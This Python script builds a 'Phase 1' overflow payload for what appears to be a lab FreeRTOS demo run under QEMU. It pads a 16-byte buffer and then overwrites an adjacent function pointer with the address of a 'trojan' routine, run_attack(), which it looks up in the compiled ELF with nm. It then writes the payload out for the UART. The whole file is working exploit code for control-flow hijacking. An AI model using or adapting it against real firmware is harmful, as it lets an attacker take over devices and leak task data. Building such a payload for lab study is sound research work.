#!/usr/bin/env python3
"""
Build the Phase 1 overflow payload for the two-phase attack.

The vulnerable input_task() reads CMD_LEN (20) bytes into a struct:
    { char buf[16]; void (*handler)(void); }
so the layout of a malicious command is:

    [ 16 filler bytes ] [ 4-byte address of run_attack() ]
     fill the buffer      overwrite the function pointer

When input_task then calls cmd.handler(), control jumps into run_attack()
(the trojan), which does the uxTaskGetSystemState leak + victim hijack.

The address is read straight from the compiled ELF, so the payload stays
correct across rebuilds even though the address changes.

Usage:
    python3 make_payload.py [path/to/demo.elf] [out.bin]
    # then feed it to QEMU's UART:
    qemu-system-arm ... -serial stdio < out.bin
"""

import subprocess
import struct
import sys

BUF_LEN = 16          # size of the vulnerable buffer in input_task()
TARGET  = "run_attack"


def find_symbol(elf, name):
    """Return the address of a symbol from the ELF via `nm`."""
    out = subprocess.check_output(["nm", elf], text=True)
    for line in out.splitlines():
        parts = line.split()
        if len(parts) == 3 and parts[2] == name:
            return int(parts[0], 16)
    raise SystemExit(f"symbol '{name}' not found in {elf}")


def main():
    elf = sys.argv[1] if len(sys.argv) > 1 else "Output/demo.elf"
    out = sys.argv[2] if len(sys.argv) > 2 else "payload.bin"

    addr = find_symbol(elf, TARGET)          # already has the Thumb bit set
    payload = b"A" * BUF_LEN + struct.pack("<I", addr)

    with open(out, "wb") as f:
        f.write(payload)

    print(f"{TARGET} = 0x{addr:08x}")
    print(f"payload  = {BUF_LEN} filler bytes + 4-byte address")
    print(f"wrote {len(payload)} bytes -> {out}")


if __name__ == "__main__":
    main()
